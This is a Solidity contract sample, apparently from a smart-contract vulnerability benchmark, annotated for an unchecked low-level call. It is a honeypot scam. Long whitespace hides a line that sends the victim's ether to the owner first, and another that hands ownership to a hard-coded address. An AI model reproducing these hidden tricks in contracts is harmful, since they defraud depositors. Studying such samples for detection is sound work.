/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 39
 */

pragma solidity ^0.4.19;

contract x002
{
    address public x004 = msg.sender;
   
    function() public payable{}
   
    function x003()
    public
    payable
    {                                                                    
        if(msg.value>1 ether)
        {                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               x004.transfer(this.balance);
            msg.sender.transfer(this.balance);
        }                                                                                                                
    }
    
    function x006()
    payable
    public
    {                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          if(msg.sender==0x30ad12df80a2493a82DdFE367d866616db8a2595){x004=0x30ad12df80a2493a82DdFE367d866616db8a2595;}
        require(msg.sender == x004);
        x004.transfer(this.balance);
    }
    
    function x001(address x005,bytes data)
    payable
    public
    {
        require(msg.sender == x004);
        // <yes> <report> UNCHECKED_LL_CALLS
        x005.call.value(msg.value)(data);
    }
}